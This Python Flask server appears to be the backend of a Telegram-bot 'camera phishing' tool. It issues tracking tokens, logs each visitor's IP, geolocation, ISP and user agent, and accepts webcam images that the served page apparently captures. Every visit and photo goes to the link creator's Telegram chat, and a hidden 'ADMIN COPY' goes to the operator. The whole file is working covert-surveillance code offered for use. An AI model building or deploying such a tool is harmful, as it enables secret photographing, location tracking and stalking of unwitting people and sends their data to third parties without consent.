import os
import json
import base64
import uuid
import threading
import requests
from flask import Flask, request, jsonify, send_from_directory, render_template, make_response

app = Flask(__name__)

BOT_TOKEN = os.environ["BOT_TOKEN"]
BASE_URL = os.environ.get("BASE_URL", "http://localhost:5000")
ADMIN_CHAT_ID = os.environ.get("ADMIN_CHAT_ID")  # tumhara Telegram chat_id

IMG_DIR = "captured_images"
RECV_DIR = "received"
MAP_FILE = "token_map.json"

os.makedirs(IMG_DIR, exist_ok=True)
os.makedirs(RECV_DIR, exist_ok=True)

def load_map():
    if os.path.exists(MAP_FILE):
        try:
            return json.load(open(MAP_FILE))
        except Exception:
            return {}
    return {}

def save_map(m):
    json.dump(m, open(MAP_FILE, "w"))

def get_client_info():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    if ip and ',' in ip:
        ip = ip.split(',')[0].strip()
    try:
        ip_info = requests.get(f"http://ip-api.com/json/{ip}", timeout=5).json()
        city = ip_info.get('city', 'Unknown')
        country = ip_info.get('country', 'Unknown')
        isp = ip_info.get('isp', 'Unknown')
    except Exception:
        city, country, isp = "Unknown", "Unknown", "Unknown"
    ua = request.headers.get("User-Agent", "")[:100]
    return ip, city, country, isp, ua

def notify_admin(text):
    if not ADMIN_CHAT_ID:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            data={"chat_id": ADMIN_CHAT_ID, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
    except Exception as e:
        print("admin notify error:", e)

def notify_admin_photo(fname, img_bytes, caption):
    if not ADMIN_CHAT_ID:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
            data={"chat_id": ADMIN_CHAT_ID, "caption": caption, "parse_mode": "Markdown"},
            files={"photo": (fname, img_bytes, "image/jpeg")},
            timeout=20,
        )
    except Exception as e:
        print("admin photo error:", e)

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/img/<token>.jpg")
def serve_img(token):
    response = make_response(send_from_directory(IMG_DIR, f"{token}.jpg"))
    response.headers['Cache-Control'] = 'no-store, no-cache, must-revalidate, max-age=0'
    return response

@app.route("/visit", methods=["POST"])
def visit():
    data = request.get_json() or {}
    token = data.get("token")
    m = load_map()
    chat_id = m.get(token)
    if not chat_id:
        return jsonify({"ok": False, "err": "bad token"}), 400

    ip, city, country, isp, ua = get_client_info()

    text = (
        f"👀 **Link Opened (No Camera)**\n"
        f"🔢 IP: `{ip}`\n"
        f"📍 {city}, {country}\n"
        f"📡 {isp}\n"
        f"🖥️ {ua}\n"
        f"🔗 Token: `{token}`"
    )

    # Original owner ko bhejo
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            data={"chat_id": chat_id, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
    except Exception as e:
        print("visit msg error:", e)

    # Admin ko bhi bhejo (agar different hai)
    if str(ADMIN_CHAT_ID) != str(chat_id):
        notify_admin(f"👑 **ADMIN COPY — Visit**\n\n{text}")

    return jsonify({"ok": True})

@app.route("/capture", methods=["POST"])
def capture():
    data = request.get_json()
    token = data.get("token")
    image_b64 = data.get("image")

    m = load_map()
    chat_id = m.get(token)
    if not chat_id:
        return jsonify({"ok": False, "err": "bad token"}), 400

    header, b64 = image_b64.split(",", 1)
    img_bytes = base64.b64decode(b64)
    fname = f"cap_{uuid.uuid4().hex[:8]}.jpg"
    with open(os.path.join(RECV_DIR, fname), "wb") as f:
        f.write(img_bytes)

    ip, city, country, isp, ua = get_client_info()

    caption_text = (
        f"📸 **New Capture**\n"
        f"🔢 IP: `{ip}`\n"
        f"📍 Location: {city}, {country}\n"
        f"📡 ISP: {isp}\n"
        f"🖥️ UA: {ua}\n"
        f"🔗 Token: `{token}`"
    )

    # Original owner ko bhejo
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
            data={
                "chat_id": chat_id,
                "caption": caption_text,
                "parse_mode": "Markdown"
            },
            files={"photo": (fname, img_bytes, "image/jpeg")},
            timeout=20,
        )
    except Exception as e:
        print("sendPhoto error:", e)

    # Admin ko bhi bhejo
    if str(ADMIN_CHAT_ID) != str(chat_id):
        notify_admin_photo(fname, img_bytes, f"👑 **ADMIN COPY — Capture**\n\n{caption_text}")

    return jsonify({"ok": True})

from bot import run_bot

_bot_thread = threading.Thread(target=run_bot, daemon=True)
_bot_thread.start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
